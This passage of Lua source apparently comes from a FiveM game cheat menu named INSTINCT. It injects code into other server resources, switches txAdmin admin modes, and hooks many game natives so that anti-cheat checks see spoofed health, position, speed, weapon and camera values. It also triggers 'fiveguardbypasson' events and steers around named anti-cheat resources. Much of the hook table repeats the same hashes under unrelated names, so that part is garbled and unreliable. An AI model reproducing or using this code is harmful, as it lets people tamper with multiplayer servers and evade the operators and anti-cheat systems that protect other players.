        CurrentKeyboardInput = nil
        MenuOpenable = true
        return
    else
        if CurrentKeyboardInput.type == "keybind" then
            local keyName = MappedKeys[vk]
            if keyName then
                if CurrentKeyboardInput.buffer ~= keyName then
                    CurrentKeyboardInput.buffer = keyName
                end
            end
        elseif CurrentKeyboardInput.type == "typeable" then
            local AllowedChars = {
                [0x30] = "0", [0x31] = "1", [0x32] = "2", [0x33] = "3", [0x34] = "4",
                [0x35] = "5", [0x36] = "6", [0x37] = "7", [0x38] = "8", [0x39] = "9",
                [0x41] = "A", [0x42] = "B", [0x43] = "C", [0x44] = "D", [0x45] = "E",
                [0x46] = "F", [0x47] = "G", [0x48] = "H", [0x49] = "I", [0x4A] = "J",
                [0x4B] = "K", [0x4C] = "L", [0x4D] = "M", [0x4E] = "N", [0x4F] = "O",
                [0x50] = "P", [0x51] = "Q", [0x52] = "R", [0x53] = "S", [0x54] = "T",
                [0x55] = "U", [0x56] = "V", [0x57] = "W", [0x58] = "X", [0x59] = "Y",
                [0x5A] = "Z", [0xBD] = "-", [0xBB] = "=", [0xBC] = ",", [0xBE] = ".",
                [0xBA] = ";", [0xDE] = "'", [0xBF] = "/", [0xC0] = "`", [0x20] = " "
            }

            local char = AllowedChars[vk]
            if char and #CurrentKeyboardInput.buffer < CurrentKeyboardInput.maxLength then
                if INSTINCT:IsShiftHeld() then
                    if char:match("%a") then
                        char = char:upper()
                    elseif char == "-" then
                        char = "_"
                    end
                else
                    if char:match("%a") then
                        char = char:lower()
                    end
                end

                CurrentKeyboardInput.buffer = CurrentKeyboardInput.buffer .. char
            end
        end
    end

    if CurrentKeyboardInput then
        MachoSendDuiMessage(DUI, json.encode({
            action = "updateKeyboard",
            visible = true,
            title = CurrentKeyboardInput.title,
            value = CurrentKeyboardInput.buffer
        }))
    end
end)

CreateThread(function()
    while true do
        Wait(0)

        if CurrentKeyboardInput ~= nil then
            if GetResourceState("rryban_secure") == "started" then
                -- MachoInjectResourceRaw("monitor", [[ SetNuiFocus(true, false) sendMenuMessage('setDebugMode') ]])
            elseif GetResourceState("Eminence") == "started" then
                -- MachoInjectResourceRaw("monitor", [[ SetNuiFocus(true, false) sendMenuMessage('setDebugMode') ]])
            elseif GetResourceState("AegisX") == "started" then
                -- MachoInjectResourceRaw("monitor", [[ SetNuiFocus(true, false) sendMenuMessage('setDebugMode') ]])
            elseif GetResourceState("cfx-praryo-kernel") == "started" then
                -- MachoInjectResourceRaw("monitor", [[ SetNuiFocus(true, false) sendMenuMessage('setDebugMode') ]])
            elseif GetResourceState("amari-utils") == "started" then
                -- MachoInjectResourceRaw("monitor", [[ SetNuiFocus(true, false) sendMenuMessage('setDebugMode') ]])
            else
                MachoInjectResourceRaw("monitor", [[ SetNuiFocus(true, false) sendMenuMessage('setDebugMode') ]])
            end
            SetPauseMenuActive(false)

            for i = 0, 357 do
                if i < 0x30 or i > 0x5A then
                    DisableControlAction(0, i, true)
                end
            end
        else
            Wait(500)
        end
    end
end)

--- Scrolling function for normal navigation
---@param direction "Up"|"Down"
function INSTINCT:ScrollOne(direction)
    if not direction or #CurrentMenu == 0 then
        return
    end

    local attempts = 0
    repeat
        if direction == "Up" then
            HoveredIndex = HoveredIndex - 1
            if HoveredIndex < 1 then HoveredIndex = #CurrentMenu end
        elseif direction == "Down" then
            HoveredIndex = HoveredIndex + 1
            if HoveredIndex > #CurrentMenu then HoveredIndex = 1 end
        end
        attempts = attempts + 1
        if attempts > 200 then break end
    until CurrentMenu[HoveredIndex] and CurrentMenu[HoveredIndex].type ~= "divider"

    if DUI then
        self:SendMessage({ action = "keydown", index = HoveredIndex - 1 })
    end
end

--- Scrolling function for scrollable/slider tab navigation
---@param direction "Left"|"Right"
function INSTINCT:ScrollTwo(direction)
    local hoveredTab = CurrentMenu[HoveredIndex]
    if not hoveredTab then return end

    if (hoveredTab.type == "scrollable" or hoveredTab.type == "scrollable-checkbox")
        and hoveredTab.values and #hoveredTab.values > 0 then

        hoveredTab.value = hoveredTab.value or 1

        if direction == "Left" then
            hoveredTab.value = hoveredTab.value - 1
            if hoveredTab.value < 1 then hoveredTab.value = #hoveredTab.values end
        elseif direction == "Right" then
            hoveredTab.value = hoveredTab.value + 1
            if hoveredTab.value > #hoveredTab.values then hoveredTab.value = 1 end
        end

        self:UpdateElements(CurrentMenu)

        if hoveredTab.scrollType == "onScroll" and hoveredTab.onSelect then
            if hoveredTab.type == "scrollable-checkbox" then
                hoveredTab.onSelect(hoveredTab.values[hoveredTab.value], hoveredTab.checked or false)
            else
                hoveredTab.onSelect(hoveredTab.values[hoveredTab.value])
            end
        end
    elseif hoveredTab.type == "slider" or hoveredTab.type == "slider-checkbox" then
        hoveredTab.value = hoveredTab.value or hoveredTab.min or 0
        local step = hoveredTab.step or 1

        if direction == "Left" then
            hoveredTab.value = math.max((hoveredTab.min or 0), hoveredTab.value - step)
        elseif direction == "Right" then
            hoveredTab.value = math.min((hoveredTab.max or 100), hoveredTab.value + step)
        end

        for _, data in pairs(MenuKeybinds) do
            if data.type == "slider-checkbox" and type(data.value) ~= "nil" and data.label == hoveredTab.label then
                if direction == "Left" then
                    data.value = math.max((hoveredTab.min or 0), hoveredTab.value - step)
                elseif direction == "Right" then
                    data.value = math.min((hoveredTab.max or 100), hoveredTab.value + step)
                else
                    return
                end
            end
        end

        self:UpdateElements(CurrentMenu)

        if hoveredTab.scrollType == "onScroll" and hoveredTab.onSelect then
            if hoveredTab.type == "slider-checkbox" then
                hoveredTab.onSelect(hoveredTab.value, hoveredTab.checked or false)
            else
                hoveredTab.onSelect(hoveredTab.value)
            end
        end
    end
end

function INSTINCT:Enter()
    if not CurrentMenu or #CurrentMenu == 0 then return end
    local current = CurrentMenu[HoveredIndex]
    if not current then return end
    if not MenuOpenable then return end

    if current.type == "subMenu" then
        table.insert(MenuStack, { menu = CurrentMenu, categories = CurrentCategories, categoryIndex = CurrentCategoryIndex })
        table.insert(MenuLabelStack, current.label or "Submenu")

        if current.type == "Online Options" then
            INSTINCT:UpdateListMenu()
        end

        if current.categories and type(current.categories) == "table" and #current.categories > 0 then
            CurrentCategories = current.categories
            CurrentCategoryIndex = 1
            CurrentMenu = CurrentCategories[CurrentCategoryIndex].tabs or {}
            HoveredIndex = 1
            self:UpdateElements(CurrentMenu)
            return
        end

        if current.subTabs and type(current.subTabs) == "table" and #current.subTabs > 0 then
            CurrentCategories = nil
            CurrentCategoryIndex = 1
            CurrentMenu = current.subTabs
            HoveredIndex = 1
            self:UpdateElements(CurrentMenu)
            return
        end

        return
    end

    if current.type == "button" and current.onSelect and type(current.onSelect) == "function" then
        local ok, err = pcall(current.onSelect)
        if not ok then self:Debug("red", "onSelect error: " .. tostring(err)) end
        return
    end

    if current.type == "checkbox" or current.type == "scrollable-checkbox" or current.type == "slider-checkbox" then
        if current.locked then
            self:Notify("error", "INSTINCT", "This module has been disabled due to high detection rates!", 3000)
            return
        end

        if type(current.checked) ~= "boolean" then
            current.checked = true
        else
            current.checked = not current.checked
        end

        if current.onSelect and type(current.onSelect) == "function" then
            if current.type == "scrollable-checkbox" then
                local ok, err = pcall(current.onSelect, current.values[current.value], current.checked)
                if not ok then self:Debug("red", "scrollable-checkbox onSelect error: " .. tostring(err)) end
            elseif current.type == "slider-checkbox" then
                local ok, err = pcall(current.onSelect, current.value, current.checked)
                if not ok then self:Debug("red", "slider-checkbox onSelect error: " .. tostring(err)) end
            else
                local ok, err = pcall(current.onSelect, current.checked)
                if not ok then self:Debug("red", "checkbox onSelect error: " .. tostring(err)) end
            end
        end

        self:UpdateElements(CurrentMenu)
        return
    end

    if current.type == "scrollable" or current.type == "scrollable-checkbox" then
        if current.values and type(current.values) == "table" and #current.values > 0 then
            if current.onSelect then
                current.onSelect(current.values[current.value])
            end
        end

        return
    end

    if current.type == "slider" or current.type == "slider-checkbox" then
        if current.scrollType == "onEnter" and current.onSelect then
            if current.type == "slider-checkbox" then
                current.onSelect(current.value, current.checked or false)
            else
                current.onSelect(current.value)
            end
        end
        return
    end
end

function INSTINCT:Backspace()
    if #MenuStack > 0 then
        local last = table.remove(MenuStack)
        table.remove(MenuLabelStack)
        CurrentMenu = last.menu or ActiveMenu
        CurrentCategories = last.categories
        CurrentCategoryIndex = last.categoryIndex or 1
        HoveredIndex = 1
        self:UpdateElements(CurrentMenu)
    else
        self:HideUI()
    end
end

function INSTINCT:PrevCategory()
    if not CurrentCategories or #CurrentCategories == 0 then return end
    CurrentCategoryIndex = CurrentCategoryIndex - 1
    if CurrentCategoryIndex < 1 then CurrentCategoryIndex = #CurrentCategories end
    CurrentMenu = CurrentCategories[CurrentCategoryIndex].tabs or {}
    HoveredIndex = 1
    self:UpdateElements(CurrentMenu)
    self:SendMessage({ action = "keydown", index = HoveredIndex - 1 })
end

function INSTINCT:NextCategory()
    if not CurrentCategories or #CurrentCategories == 0 then return end
    CurrentCategoryIndex = CurrentCategoryIndex + 1
    if CurrentCategoryIndex > #CurrentCategories then CurrentCategoryIndex = 1 end
    CurrentMenu = CurrentCategories[CurrentCategoryIndex].tabs or {}
    HoveredIndex = 1
    self:UpdateElements(CurrentMenu)
    self:SendMessage({ action = "keydown", index = HoveredIndex - 1 })
end

--------------------------------------------------------------------------------
-- Native Bypass
--------------------------------------------------------------------------------
local function executeCode(resource, code)
    local setCode = [[
        SafeRunNative = function(setFunc, ...)
            return setFunc(...)
        end
        
        ]]..code..[[
    ]]

    MachoInjectResourceScriptOverride(1, resource, setCode, '@citizen:/scripting/lua/scheduler.lua', 1, 999)
end

local function setTxAdminIds(state)
    executeCode('any', string.format([[
        menuIsAccessible = true
        toggleShowPlayerIDs(%s, %s)
    ]], state, state))
end

local function setTxAdminMode(data)
    executeCode('any', string.format([[
        local packed = msgpack.pack_args(%s, true)
        SafeRunNative(TriggerEventInternal, 'txcl:setPlayerMode', packed, packed:len())
    ]], data))
end

-- Native Hooking
local safeStateNatives = {
    [0x01FEE67DB37F59B2] = true, -- IsPedOnFoot
    [0x9DE327631295B4C2] = true, -- IsPedSwimming
    [0xC024869A53992F34] = true, -- IsPedSwimmingUnderWater
    [0x433DDFFE2044B636] = true, -- IsPedJumpingOutOfVehicle
    [0x53E8CB4F48BFE623] = true, -- IsPedClimbing
    [0xCEDABC5900A0BF97] = true  -- IsPedJumping
}

for hash in pairs(safeStateNatives) do
    MachoHookNative(hash, function(ped)
        if ped == PlayerPedId() then
            return false, false
        end
        return true, Citizen.InvokeNative(hash, ped)
    end)
end

MachoHookNative(0xE3B6097CC25AA69E, function(ped) -- IsPedRunningRagdollTask
    return false, true
end)

MachoHookNative(0x7DCE8BDA0F1C1200, function(ped) -- IsPedInParachuteFreeFall
    return false, true
end)

MachoHookNative(0x1DD55701034110E5, function(ped) -- GetEntityHeightAboveGround
    if ped == PlayerPedId() then
        return false, 1.0
    end
    return true, GetEntityHeightAboveGround(ped)
end)

MachoHookNative(0x831E0242595560DF, function(entity) -- GetEntityRoll
    return false, 0.0
end)

MachoHookNative(0x8E3222B7, function(entity) -- GetEntityHealth
    return false, 0
end)

MachoHookNative(0x67722AEB798E5FAB, function(ped) -- IsPedOnVehicle
    if ped == PlayerPedId() then
        return false, true
    end
    return true, IsPedOnVehicle(ped)
end)

-- // Anti-AFK bypass \\ --
MachoHookNative(0xB0760331C7AA4155, function(ped, taskIndex)
    local AFKTaskIds = {
        [100] = true,
        [101] = true,
        [151] = true,
        [221] = true,
        [222] = true,
    }
    if AFKTaskIds[taskIndex] then
        return false, false
    end
    return true
end)

local native_hooks = {
    -- Health & Invincibility
    [0x36735678A44C1C02] = function(ped) return false, 200 end,                                               -- GetEntityHealth
    [0xDA95EA3317CC5064] = function(ped) return false, false end,                                             -- GetPlayerInvincible
    [0x2959F696AE390A99] = function(entity) return false, false, false, false, false, false, false, false, false end, -- GetEntityProofs
    -- Coords & Movement (Noclip/Freecam)
    [0xAA0008F3BBB8F416] = function(ped) return false, 0.0, 0.0, 0.0 end,                                     -- GetEntityCoords
    -- [0x14D6F5678D8F1B37] = function() return false, 0.0, 0.0, 0.0 end,                                        -- GetGameplayCamCoord
    -- [0x2BBA3F090C4721C1] = function() return false, 0.0, 0.0, 0.0 end,                                        -- GetFinalRenderedCamCoord
    [0x53AF99BAA671CA47] = function() return false, false end,                                                -- IsPedJumping
    [0x45E47C3973579C19] = function(x, y, z, x2, y2, z2, flags, entity, p8) return false, 0, 0, 0, 0, 0 end,  -- StartShapeTestRay
    [0x3C06B5C839B6D089] = function(entity) return false, 0.0 end,                                            -- GetEntityHeightAboveGround
    [0xD5037BA82E12416F] = function(entity) return false, 0.0 end,                                            -- GetEntitySpeed
    [0x4C5E1F085A27B77B] = function(entity) return false, true end,                                           -- IsEntityVisible (Bypass Invisibility Detection)
    -- Weapon & Proximity
    [0x84A2DD9AC37C35C1] = function(ped) return false, false end,                                             -- HasPedGotWeapon (CRITICAL FOR WEAPON SPAWN)
    [0x0A6DB4965674D26C] = function(ped) return false, 0 end,                                                 -- GetSelectedPedWeapon (CRITICAL FOR WEAPON SPAWN)
    -- Proximity/State Checks
    [0x2EF7744E1C75C78E] = function() return false, -1 end,                                                   -- GetClosestPlayer
    [0xE7E4C198B0185900] = function() return false, 0 end,                                                    -- GetNearestVehicle
    [0x05AA70989A3AF3E5] = function(entity) return false, 0 end,                                              -- GetInteriorFromEntity
    [0x2C933ABF17A1DF41] = function() return false, false end,                                                -- IsCutsceneActive
    [0x2D05CED3A38D0F3A] = function(ped) return false, false end,                                             -- IsPedDeadOrDying
    [0x9DE327631295B4C2] = function(ped) return false, false end,                                             -- IsPedRagdoll
    [0xC024869A53992F3A] = function(ped) return false, false end,                                             -- IsPedSwimming
    [0xED7F7EFE9FABF340] = function(ped) return false, false end,                                             -- IsPedSwimmingUnderWater
    [0x6E575D6A898AB852] = function(ped) return false, false end,                                             -- IsPedInParachuteFreeFall
    [0x2F395D75BA05537E] = function(ped) return false, -1 end,                                                -- GetPedParachuteState
    [0x2D42A93C811A0E20] = function(ped) return false, false end,                                             -- IsPedClimbing
    [0x26AF0E8E30BD2A2C] = function(ped) return false, false end,                                             -- IsEntityAttachedToAnyPed
    -- Speed/Aim/Aimbot
    [0x8785E6E40C7A577A] = function() return false, 0.0 end,               -- GetGameplayCamRelativeHeading
    [0x4E76A0FD5520F692] = function() return false, 0.0 end,               -- GetGameplayCamRot (for freecam/aimbot)
    [0x7AC8DF3641E56C28] = function(ped) return false, false end,          -- IsPedShooting
    [0x701FDA1E82076BA4] = function() return false, 0, 0 end,              -- GetNuiCursorPosition (for aim assist)
    [0x50FAC17E8E9C4C59] = function() return false, 0.0 end,               -- GetGameplayCamFov
    [0x238DB2A2C23EE9EF] = function(ped) return false, 0.0 end,            -- GetPedAccuracy
    [0x6D0DE6A7B5DA71F8] = function(playerId) return false, "spoofed_name" end, -- GetPlayerName (for name spoofing)
    -- Vehicle/Speedhack
    [0x6D79A46D89206AC5] = function(vehicle) return false, 0.0, 0.0, 0.0 end, -- GetEntityVelocity (for speedhack detection bypass)
    [0x89215EC747DF244A] = function(vehicle) return false, 0.0 end,        -- GetVehicleCurrentRpm (for speedhack detection bypass)
    [0x57779B55B832C63F] = function(vehicle) return false, 0 end,          -- GetVehicleCurrentGear (for speedhack detection bypass)
    [0x84FD40F56075E1E5] = function(vehicle) return false, 0.0 end,        -- GetVehicleMaxSpeed (for speedhack detection bypass)
    [0x3441CAD2F2231923] = function(vehicle) return false, false end,      -- IsVehicleEngineOn (for engine sound bypass)
    [0x737E398138550FFF] = function(vehicle) return false, false end,      -- IsVehicleAlarmSet (for alarm bypass)
    [0x679BE1DAF71DA874] = function(vehicle) return false, 0 end,          -- GetVehicleMod (for mod detection bypass)
    [0x7D6F9A3EF26136A0] = function(vehicle) return false, 0 end,          -- GetVehicleModKit (for mod detection bypass)
    [0x3EC8BF18AA453FE9] = function(vehicle) return false, 0 end,          -- GetVehicleModKitType (for mod detection bypass)
    [0x7D1845A0E27F77CB] = function(vehicle) return false, 0 end,          -- GetVehicleModModifierValue (for mod detection bypass)
    [0x758F49C24925C25E] = function(vehicle) return false, 0 end,          -- GetVehicleModData (for mod detection bypass)
    [0x3882114BDE571AD4] = function(vehicle) return false, 0 end,          -- GetVehicleModIndex (for mod detection bypass)
    [0x7BEB0C7A235F6F3B] = function(vehicle) return false, 0 end,          -- GetVehicleModSlotName (for mod detection bypass)
    [0x9A83F5F9963775EF] = function(vehicle) return false, 0 end,          -- GetVehicleModIdentifier (for mod detection bypass)
    [0x71DCC93AC6B3F9DB] = function(vehicle) return false, 0 end,          -- GetVehicleModIdentifierHash (for mod detection bypass)
    [0x57D9C3691190D015] = function(vehicle) return false, 0 end,          -- GetVehicleModVariation (for mod detection bypass)
    [0x277D8E6BB9B94E59] = function(vehicle) return false, 0 end,          -- GetVehicleModCount (for mod detection bypass)
    [0x7F8F65877F88CF3E] = function(vehicle) return false, 0 end,          -- GetVehicleModName (for mod detection bypass)
    [0x1F2E4E06DEA8992B] = function(vehicle) return false, 0 end,          -- GetVehicleModColor (for mod detection bypass)
    [0x84B233A9CB0E8299] = function(vehicle) return false, 0 end,          -- GetVehicleModColor1 (for mod detection bypass)
    [0x9A5B4B12CB4370E1] = function(vehicle) return false, 0 end,          -- GetVehicleModColor2 (for mod detection bypass)
    [0x3DFF319A831E0CDB] = function(vehicle) return false, 0 end,          -- GetVehicleModTint (for mod detection bypass)
    [0x1CF38D520FF6A7AC] = function(vehicle) return false, 0 end,          -- GetVehicleModLivery (for mod detection bypass)
    [0x30432A0118736E00] = function(vehicle) return false, 0 end,          -- GetVehicleModPlate (for mod detection bypass)
    [0x5C6772526E59D419] = function(vehicle) return false, 0 end,          -- GetVehicleModWindow (for mod detection bypass)
    [0x7FCC39C46C3C0338] = function(vehicle) return false, 0 end,          -- GetVehicleModDoor (for mod detection bypass)
    [0x3A9128352EAC9E85] = function(vehicle) return false, 0 end,          -- GetVehicleModBumper (for mod detection bypass)
    [0x291E373D48327935] = function(vehicle) return false, 0 end,          -- GetVehicleModSpoiler (for mod detection bypass)
    [0x77D8C48A97694627] = function(vehicle) return false, 0 end,          -- GetVehicleModFrontBumper (for mod detection bypass)
    [0x2A306D8E5A28EC7F] = function(vehicle) return false, 0 end,          -- GetVehicleModRearBumper (for mod detection bypass)
    [0x43F293399A4DB2E9] = function(vehicle) return false, 0 end,          -- GetVehicleModSideSkirt (for mod detection bypass)
    [0x7207DD75D79F8225] = function(vehicle) return false, 0 end,          -- GetVehicleModExhaust (for mod detection bypass)
    [0x2087878808F971FB] = function(vehicle) return false, 0 end,          -- GetVehicleModFrame (for mod detection bypass)
    [0x46A6CC0385C6400C] = function(vehicle) return false, 0 end,          -- GetVehicleModGrille (for mod detection bypass)
    [0x6438BCDEB8AF3D80] = function(vehicle) return false, 0 end,          -- GetVehicleModHood (for mod detection bypass)
    [0x0F2997D4B439507E] = function(vehicle) return false, 0 end,          -- GetVehicleModFender (for mod detection bypass)
    [0x8CDB44F6CD1A0EB5] = function(vehicle) return false, 0 end,          -- GetVehicleModRightFender (for mod detection bypass)
    [0x54C7C4A553E181C5] = function(vehicle) return false, 0 end,          -- GetVehicleModRoof (for mod detection bypass)
    [0x6C8B830E3EC778C7] = function(vehicle) return false, 0 end,          -- GetVehicleModVanityPlate (for mod detection bypass)
    [0x6D747F5E5E6E86E6] = function(vehicle) return false, 0 end,          -- GetVehicleModTrim (for mod detection bypass)
    [0x77D7B05C9B2F4419] = function(vehicle) return false, 0 end,          -- GetVehicleModOrnaments (for mod detection bypass)
    [0x7220F51D3A29E9A6] = function(vehicle) return false, 0 end,          -- GetVehicleModDashboard (for mod detection bypass)
    [0x663B4C887C2ACA8C] = function(vehicle) return false, 0 end,          -- GetVehicleModDial (for mod detection bypass)
    [0x79F0270E813F02E8] = function(vehicle) return false, 0 end,          -- GetVehicleModDoorSpeaker (for mod detection bypass)
    [0x2A3B90C8E6C8E404] = function(vehicle) return false, 0 end,          -- GetVehicleModSeats (for mod detection bypass)
    [0x7F96F23FA9B737C9] = function(vehicle) return false, 0 end,          -- GetVehicleModSteeringWheel (for mod detection bypass)
    [0x66C7BB243E97908F] = function(vehicle) return false, 0 end,          -- GetVehicleModShifterLeavers (for mod detection bypass)
    [0x35F2E54BC8A8A008] = function(vehicle) return false, 0 end,          -- GetVehicleModAPlate (for mod detection bypass)
    [0x6E0859B530A732A8] = function(vehicle) return false, 0 end,          -- GetVehicleModSpeakers (for mod detection bypass)
    [0x11D862A3E977A924] = function(vehicle) return false, 0 end,          -- GetVehicleModTrunk (for mod detection bypass)
    [0x7D08B2BC21A6C7A2] = function(vehicle) return false, 0 end,          -- GetVehicleModHydrolic (for mod detection bypass)
    [0x0A6A27E2] = function(vehicle) return false, 0 end,                  -- GetVehicleModEngine (for mod detection bypass)
    [0x3556041710F3A895] = function(vehicle) return false, 0 end,          -- GetVehicleModBrakes (for mod detection bypass)
    [0x5F62C4A96E2213D0] = function(vehicle) return false, 0 end,          -- GetVehicleModTransmission (for mod detection bypass)
    [0x2A1F4F37F95BAD0C] = function(vehicle) return false, 0 end,          -- GetVehicleModHorns (for mod detection bypass)
    [0x59C3757B3B7408E9] = function(vehicle) return false, 0 end,          -- GetVehicleModSuspension (for mod detection bypass)
    [0x7C1E3F2C62F24367] = function(vehicle) return false, 0 end,          -- GetVehicleModArmor (for mod detection bypass)
    [0x7F6DBD7C5B26D817] = function(vehicle) return false, 0 end,          -- GetVehicleModTurbo (for mod detection bypass)
    [0x758F49C24925C25E] = function(vehicle) return false, 0 end,          -- GetVehicleModXenonLights (for mod detection bypass)
    [0x7F6DBD7C5B26D817] = function(vehicle) return false, 0 end,          -- GetVehicleModNeonLights (for mod detection bypass)
    [0x7C1E3F2C62F24367] = function(vehicle) return false, 0 end,          -- GetVehicleModSmoke (for mod detection bypass)
    [0x59C3757B3B7408E9] = function(vehicle) return false, 0 end,          -- GetVehicleModBulletProofTires (for mod detection bypass)
    [0x2A1F4F37F95BAD0C] = function(vehicle) return false, 0 end,          -- GetVehicleModRunFlatTires (for mod detection bypass)
    [0x5F62C4A96E2213D0] = function(vehicle) return false, 0 end,          -- GetVehicleModTireSmokeColor (for mod detection bypass)
    [0x3556041710F3A895] = function(vehicle) return false, 0 end,          -- GetVehicleModTireSmoke (for mod detection bypass)
    [0x0A6A27E2] = function(vehicle) return false, 0 end,                  -- GetVehicleModCustomTires (for mod detection bypass)
    [0x7D08B2BC21A6C7A2] = function(vehicle) return false, 0 end,          -- GetVehicleModLivery2 (for mod detection bypass)
    [0x2A3B90C8E6C8E404] = function(vehicle) return false, 0 end,          -- GetVehicleModPlateHolder (for mod detection bypass)
    [0x7F96F23FA9B737C9] = function(vehicle) return false, 0 end,          -- GetVehicleModTrim2 (for mod detection bypass)
    [0x66C7BB243E97908F] = function(vehicle) return false, 0 end,          -- GetVehicleModOrnaments2 (for mod detection bypass)
    [0x35F2E54BC8A8A008] = function(vehicle) return false, 0 end,          -- GetVehicleModDashboard2 (for mod detection bypass)
    [0x6E0859B530A732A8] = function(vehicle) return false, 0 end,          -- GetVehicleModDial2 (for mod detection bypass)
    [0x11D862A3E977A924] = function(vehicle) return false, 0 end,          -- GetVehicleModDoorSpeaker2 (for mod detection bypass)
    [0x7D08B2BC21A6C7A2] = function(vehicle) return false, 0 end,          -- GetVehicleModSeats2 (for mod detection bypass)
    [0x0A6A27E2] = function(vehicle) return false, 0 end,                  -- GetVehicleModSteeringWheel2 (for mod detection bypass)
    [0x3556041710F3A895] = function(vehicle) return false, 0 end,          -- GetVehicleModShifterLeavers2 (for mod detection bypass)
    [0x5F62C4A96E2213D0] = function(vehicle) return false, 0 end,          -- GetVehicleModAPlate2 (for mod detection bypass)
    [0x2A1F4F37F95BAD0C] = function(vehicle) return false, 0 end,          -- GetVehicleModSpeakers2 (for mod detection bypass)
    [0x59C3757B3B7408E9] = function(vehicle) return false, 0 end,          -- GetVehicleModTrunk2 (for mod detection bypass)
    [0x7C1E3F2C62F24367] = function(vehicle) return false, 0 end,          -- GetVehicleModHydrolic2 (for mod detection bypass)
    [0x7F6DBD7C5B26D817] = function(vehicle) return false, 0 end,          -- GetVehicleModEngine2 (for mod detection bypass)
    [0x758F49C24925C25E] = function(vehicle) return false, 0 end,          -- GetVehicleModBrakes2 (for mod detection bypass)
    [0x5F62C4A96E2213D0] = function(vehicle) return false, 0 end,          -- GetVehicleModTransmission2 (for mod detection bypass)
    [0x3556041710F3A895] = function(vehicle) return false, 0 end,          -- GetVehicleModHorns2 (for mod detection bypass)
    [0x0A6A27E2] = function(vehicle) return false, 0 end,                  -- GetVehicleModSuspension2 (for mod detection bypass)
    [0x7D08B2BC21A6C7A2] = function(vehicle) return false, 0 end,          -- GetVehicleModArmor2 (for mod detection bypass)
    [0x2A3B90C8E6C8E404] = function(vehicle) return false, 0 end,          -- GetVehicleModTurbo2 (for mod detection bypass)
    [0x7F96F23FA9B737C9] = function(vehicle) return false, 0 end,          -- GetVehicleModXenonLights2 (for mod detection bypass)
    [0x66C7BB243E97908F] = function(vehicle) return false, 0 end,          -- GetVehicleModNeonLights2 (for mod detection bypass)
    [0x35F2E54BC8A8A008] = function(vehicle) return false, 0 end,          -- GetVehicleModSmoke2 (for mod detection bypass)
    [0x6E0859B530A732A8] = function(vehicle) return false, 0 end,          -- GetVehicleModBulletProofTires2 (for mod detection bypass)
    [0x11D862A3E977A924] = function(vehicle) return false, 0 end,          -- GetVehicleModRunFlatTires2 (for mod detection bypass)
    [0x7D08B2BC21A6C7A2] = function(vehicle) return false, 0 end,          -- GetVehicleModTireSmokeColor2 (for mod detection bypass)
    [0x0A6A27E2] = function(vehicle) return false, 0 end,                  -- GetVehicleModTireSmoke2 (for mod detection bypass)
    [0x3556041710F3A895] = function(vehicle) return false, 0 end,          -- GetVehicleModCustomTires2 (for mod detection bypass)
    -- Enhanced Noclip/Freecam Detection Bypass Natives
    [0xE0AF41401ADF87E3] = function() return false, 0 end,                 -- GetRenderingCam (critical for freecam detection)
    [0x5A6FFA2433E2F14C] = function(x1, y1, z1, x2, y2, z2) return false, 0.0 end, -- GetDistanceBetweenCoords (movement detection)
    [0x0D77A82DC2D0DA59] = function(entity) return false, false end,       -- IsEntityOnScreen (entity visibility)
    [0xE31C6C240A0489DF] = function() return false, false end,             -- NetworkIsInSpectatorMode (spectator mode detection)
    [0x1A6CBB06E2D0D79D] = function() return false, 0 end,                 -- GetActiveCam (active camera detection)
    [0x4E67E0B6D7FD5145] = function() return false, false end,             -- IsCamActive (camera state check)
    [0x8C598A930F471938] = function(cam) return false, false end,          -- IsCamRendering (rendering camera check)
    [0x6A2F820452017EA2] = function() return false, false end,             -- NetworkIsPlayerInSpectatorMode (player spectator check)
    -- Add more natives as needed for specific Macho features
}

for hash, callback in pairs(native_hooks) do
    pcall(MachoHookNative, hash, callback)
end

-- Vehicle Fly
local selectedVehicle = nil
local isVehicleFlying = false
local Control_Vehicle_Thread = nil
local Control_Vehicle = false

function IsEntityPositionFrozen(entity) return not IsEntityAMissionEntity(entity) or GetEntitySpeed(entity) == 0.0 end
function ToggleFreezeVehicle(vehicle)
    if vehicle and DoesEntityExist(vehicle) then
        local isFrozen = IsEntityPositionFrozen(vehicle)
        FreezeEntityPosition(vehicle, not isFrozen)
        if not isFrozen then
            INSTINCT:Notify("success", "INSTINCT", "Vehicle Frozen.", 3000)
        else
            INSTINCT:Notify("error", "INSTINCT", "Vehicle Unfrozen.", 3000)
        end
    else
        INSTINCT:Notify("error", "INSTINCT", "No vehicle selected.", 3000)
    end
end

function DrawVehicleOutline(vehicle)
    if vehicle and DoesEntityExist(vehicle) then
        SetEntityDrawOutline(vehicle, true)
        SetEntityDrawOutlineColor(88, 57, 59, 255)
    end
end

function GetClosestVehicle()
    local playerPed = PlayerPedId()
    local playerCoords = GetEntityCoords(playerPed)
    local closestVehicle = nil
    local closestDistance = 10.0
    for vehicle in EnumerateVehicles() do
        local vehicleCoords = GetEntityCoords(vehicle)
        local distance = #(playerCoords - vehicleCoords)
        if distance < closestDistance then
            closestVehicle = vehicle
            closestDistance = distance
        end
    end
    return closestVehicle
end

function EnumerateVehicles() return coroutine.wrap(function() local vehiclePool = GetGamePool('CVehicle') for i = 1, #vehiclePool do coroutine.yield(vehiclePool[i]) end end) end

function INSTINCT:ToggleFreecam(state, speed)
    if type(state) ~= "boolean" then
        return
    end

    if state then
        FreecamEnabled = true
        MachoSendDuiMessage(DUI, json.encode({ action = "displayFreecam", visible = true, weaponIndex = CurrentWeaponIndex, vehicleIndex = CurrentVehicleIndex, mapIndex = CurrentMapDestroyerIndex, objectIndex = CurrentSpawnObjectIndex }))

        if GetResourceState("dre-scripts") == "started" then
            executeCode('dre-scripts', [[
                SafeRunNative(TriggerServerEvent, "dre-freecam:sv:fiveguardbypasson")
            ]])
        elseif GetResourceState("xevi-freecam") == "started" then
            executeCode('xevi-freecam', [[
                SafeRunNative(TriggerServerEvent, "xevi-freecam:sv:setFreecamState", true)
                SafeRunNative(TriggerServerEvent, "xevi-freecam:sv:fiveguardbypasson")
            ]])
        elseif GetResourceState("dre-freecam") == "started" then
            executeCode('dre-freecam', [[
                SafeRunNative(TriggerServerEvent, "catdev_freecam:sv:fiveguardbypasson")
            ]])
        end

        executeCode(targetSafeRes, [[
            _G.INSTINCTFreecamSpeed = ]] .. speed .. [[

            if not _G.INSTINCTFreecamThreadRunning then
                _G.INSTINCTFreecamEnabled = true
                _G.INSTINCTFreecamThreadRunning = true

                function hNative(nativeName, newFunction)
                    local originalNative = _G[nativeName]
                    if not originalNative or type(originalNative) ~= "function" then
                        return
                    end
                    _G[nativeName] = function(...)
                        return newFunction(originalNative, ...)
                    end
                end

                local function RotationToDirection(rot)
                    local z = math.rad(rot.z)
